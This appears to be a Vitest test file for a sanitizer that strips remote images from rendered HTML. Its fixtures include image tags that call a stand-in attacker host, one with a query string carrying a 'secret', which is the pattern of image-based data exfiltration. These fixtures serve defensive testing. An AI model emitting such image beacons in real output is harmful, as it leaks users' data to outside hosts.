import { describe, expect, it } from 'vitest';
import { blockRemoteImages } from './block-remote-images';

describe('blockRemoteImages (T-674)', () => {
  it.each([
    '<img src="https://attacker.example/p?d=secret" alt="x">',
    '<img src="http://attacker.example/a.png">',
    '<img src="//attacker.example/a.png">',
    '<img src="HTTPS://attacker.example/a.png">',
    '<img src="ftp://attacker.example/a.png">',
    '<img srcset="https://attacker.example/a.png 2x" src="a.png">',
    '<picture><source srcset="https://attacker.example/a.webp"><img src="a.png"></picture>',
  ])('leaves no remote image in %s', (html) => {
    const out = blockRemoteImages(html);
    const doc = new DOMParser().parseFromString(out, 'text/html');
    for (const el of Array.from(doc.querySelectorAll('img, source'))) {
      expect(el.getAttribute('src') ?? '').not.toMatch(/^(https?:|ftp:|\/\/)/i);
      expect(el.getAttribute('srcset') ?? '').not.toContain('attacker.example');
    }
  });

  it('replaces a blocked image by a visible placeholder with its alt text', () => {
    const out = blockRemoteImages('<p><img src="https://a.example/x.png" alt="logo"></p>');
    expect(out).not.toContain('<img');
    expect(out).toContain('md-image-blocked');
    expect(out).toContain('logo');
  });

  it('keeps data:, blob:, file:, drive-path and relative images (nothing leaves the machine)', () => {
    const html = '<img src="data:image/png;base64,AAAA"><img src="blob:x"><img src="assets/a.png"><img src="file:///Users/x/shot.png"><img src="C:\\shots\\a.png">';
    expect(blockRemoteImages(html)).toBe(html);
  });

  it('returns html without images untouched', () => {
    expect(blockRemoteImages('<p>hi</p>')).toBe('<p>hi</p>');
  });
});
